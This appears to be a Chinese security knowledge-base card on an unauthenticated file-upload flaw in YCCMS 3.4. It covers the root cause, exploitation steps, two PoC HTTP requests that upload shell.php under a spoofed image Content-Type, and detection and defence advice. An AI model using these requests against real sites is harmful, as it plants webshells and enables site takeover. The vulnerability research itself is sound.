---
id: web-generic-file-upload-yccms-callaction-content-type-unauth
title: YCCMS 3.4 CallAction 免登录文件上传：LogoUpload/FileUpload 仅校验客户端 Content-Type，伪造 image/* 即落盘 PHP
type: scenario
domain: web
path: web/generic/file-upload
technique: yccms-callaction-content-type-unauth-upload
tags:
- php
- yccms
- cms
- file-upload
- content-type
- mime
- webshell
- unauth
cve: []
severity: high
confidence: high
affected_versions: YCCMS v3.4
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1184
  verified_at: '2026-12-13T19:41:50+08:00'
  notes: 已对照原文与图 02/04/06/07/08 核对：upLoad 与 xhUp 请求均无 Cookie 头且响应新建 PHPSESSID，伪造 Content-Type 后文件先落盘（view/index/images/logo.php、uploads/20200509133351770.php）再报图片处理警告，卡内落盘先于处理、路径与白名单 MIME 均与原文一致；affected_versions 按原文 v3.4；未实际复现
url: /docs/web/generic/file-upload/web-generic-file-upload-yccms-callaction-content-type-unauth/
draft: false
kb_aliases:
- YCCMS 任意文件上传
- YCCMS 未授权上传
- CallAction upLoad
- CallAction xhUp
- LogoUpload checkType
- FileUpload checkType
---

## 一句话结论

YCCMS 3.4 的 `controller/CallAction.class.php` 里两个上传动作 `upLoad`（LogoUpload 类，字段 `pic`）与 `xhUp`（FileUpload 类，字段 `filedata`）都不判断登录态，且类型校验只比较上传 part 的 `Content-Type` 与类内白名单数组；把 PHP 文件的 part 头改成 `image/png`/`image/jpeg` 上传，脚本即按原后缀落到 Web 可访问目录（`view/index/images/`、`uploads/`），直接访问即执行。

## 原理

- **校验对象是客户端提示值**：两个类的 `checkType()` 均为 `if (!in_array($this->type, $this->typeArr)) 报错`，`$this->type` 取自 `$_FILES[字段]['type']`，即 multipart part 的 `Content-Type` 头，完全由请求方控制，与服务端对文件真实内容的判断无关。
- **白名单只挡非图片 MIME**：LogoUpload 的 `$typeArr = array('image/png','image/x-png')`；FileUpload 的 `$typeArr = array('image/jpeg','image/pjpeg','image/png','image/x-png','image/gif')`。改成其中任一值即通过，文件名后缀不做二次校验，`shell.php` 保留 `.php` 落盘。
- **无登录态检查**：`upLoad`/`xhUp` 方法体只判断 `$_POST['send']` 或 `$_GET['type']`，不读 `$_SESSION`；后台路由 `/admin/?a=call&m=...` 直接分发到该控制器，匿名请求即可触发。
- **落盘先于图片处理**：上传后代码会 new Image 并调用 `xhImg()/out()` 尝试按 GIF 等格式处理；即使处理阶段报 `imagecreatefromgif(): ... is not a valid GIF file` 之类的警告并弹出失败提示，文件在进入处理前已经移动到目标目录，仍可访问执行——响应里的"失败"提示不代表文件没落地。
- **命名与路径**：`upLoad` 把文件按 `<模板名>.<攻击者后缀>` 存到 `view/index/images/`（实测 `logo.php`）；`xhUp` 按时间戳重命名为 `uploads/<时间戳>.<攻击者后缀>`，并在 JSON 响应 `msg` 中回显路径。

## 触发条件

- 目标为 YCCMS v3.4（该 CMS 的 v3.4 发行包）。
- `/admin/?a=call&m=upLoad` 或 `/admin/?a=call&m=xhUp&type=xh` 可从攻击者网络访问，未被网关/WAF 拦截。
- `uploads/`、`view/index/images/` 目录可写且位于 Web 根内、后缀被 PHP 解析。

## 利用步骤

1. 匿名 POST `multipart/form-data` 到 `/admin/?a=call&m=xhUp&type=xh`，表单字段 `filedata`，文件名 `shell.php`，part 的 `Content-Type` 改为 `image/jpeg`（或 png/gif 白名单值），内容为 PHP 代码（可加 `GIF89a` 前缀，非必需）。
2. 响应中虽有图片处理警告，但 JSON `msg` 会回显 `uploads/<时间戳>.php` 的实际路径。
3. 访问该路径，确认 PHP 执行（另一入口 `upLoad` 固定落在 `view/index/images/logo.php`，访问同理）。
4. 以 WebShell 继续控制站点；无登录要求，无需任何凭据。

## PoC

```http
POST /admin/?a=call&m=xhUp&type=xh HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="filedata"; filename="shell.php"
Content-Type: image/jpeg

<?php echo "pwned"; ?>
------x--
```

LogoUpload 入口等价：

```http
POST /admin/?a=call&m=upLoad HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="pic"; filename="shell.php"
Content-Type: image/png

<?php echo "pwned"; ?>
------x--
```

注意：两个入口都会先落盘再尝试图片处理，响应提示"此图片类型本系统不支持"等失败文案时，脚本文件仍在目标目录。

## 变体与关联

- 关联：[[web-generic-file-upload-content-type-trust-bypass]]（同一手法的通用卡：仅信任 multipart Content-Type 的上传校验可被改包绕过）
- 关联：[[web-generic-auth-yccms-admin-update-password-noauth]]（同系统未授权改管理员密码，可组合接管后台）
- 关联：[[web-generic-file-inclusion-yccms-picaction-pid-unlink]]（同系统 pid 数组路径穿越 unlink 任意文件删除）
- 变体：`upLoad` 与 `xhUp` 是两个独立类实例（LogoUpload / FileUpload），白名单 MIME 集合略有差别，审计时应对同控制器内所有 new Upload 类逐一确认校验来源。
- 边界：若上传目录禁用了脚本解析、或前端网关按文件头复核（finfo/getimagesize），该手法失效。

## 检测与防御

- 检测：匿名请求 `/admin/?a=call&m=upLoad|xhUp`；multipart part 的 Content-Type 与文件名后缀、文件头不一致；`uploads/`、`view/index/images/` 出现脚本后缀文件；上传后紧接对该路径的访问。
- 防御：不使用 `$_FILES['type']` 做类型判断，改用 `finfo_file()/getimagesize()` 校验真实内容；后缀白名单 + 重命名；上传目录移出 Web 根或禁止脚本执行；对后台路由统一强制登录态校验。
